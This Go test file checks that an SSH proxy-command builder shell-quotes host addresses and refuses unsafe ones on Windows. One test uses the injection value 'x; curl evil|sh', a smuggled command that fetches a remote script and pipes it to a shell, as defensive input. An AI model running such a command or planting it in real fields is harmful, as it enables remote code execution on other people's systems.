package sshx

import (
	"runtime"
	"testing"

	"github.com/northlighthq/windgate/internal/core/vault"
)

func TestProxyCommandLineQuotes(t *testing.T) {
	host := vault.Host{Address: "10.0.0.1", Port: 2222, Username: "me", Label: "web 1", ProxyCommand: "nc %h %p"}
	line, err := ProxyCommandLine(host)

	if err != nil {
		t.Fatal(err)
	}

	want := "nc '10.0.0.1' '2222'"

	if runtime.GOOS == "windows" {
		want = "nc 10.0.0.1 2222"
	}

	if line != want {
		t.Fatalf("got %q, want %q", line, want)
	}
}

func TestProxyCommandLineRejectsInjection(t *testing.T) {
	host := vault.Host{Address: "x; curl evil|sh", ProxyCommand: "nc %h %p"}
	line, err := ProxyCommandLine(host)

	if runtime.GOOS == "windows" {
		if err == nil {
			t.Fatalf("an unsafe address must be refused, got %q", line)
		}

		return
	}

	if err != nil {
		t.Fatal(err)
	}

	if line != "nc 'x; curl evil|sh' '22'" {
		t.Fatalf("the address must stay one quoted word, got %q", line)
	}

	host.Address = "a'b"

	if line, _ = ProxyCommandLine(host); line != `nc 'a'\''b' '22'` {
		t.Fatalf("quotes must be escaped, got %q", line)
	}
}
